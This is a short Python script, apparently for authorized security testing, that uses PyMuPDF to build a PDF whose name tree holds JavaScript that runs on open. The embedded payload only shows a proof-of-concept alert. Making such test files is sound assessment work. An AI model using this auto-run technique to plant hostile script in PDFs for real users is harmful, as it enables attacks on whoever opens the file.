import fitz

pdf = fitz.open()
page = pdf.new_page()

page.insert_text(
    (72, 72),
    "PDF XSS Testing - Authorized Security Assessment"
)

# Embed JavaScript in the PDF name tree using the PDF object API
# supported by this PyMuPDF version.
javascript_xref = pdf.get_new_xref()
pdf.update_object(
    javascript_xref,
    '<< /S /JavaScript /JS (app.alert("XSS PoC - JavaScript executed inside PDF");) >>',
)

catalog_xref = pdf.pdf_catalog()
pdf.xref_set_key(
    catalog_xref,
    "Names",
    "<< /JavaScript << /Names [(XSS_PoC) %d 0 R] >> >>" % javascript_xref,
)

pdf.save("xss_test.pdf")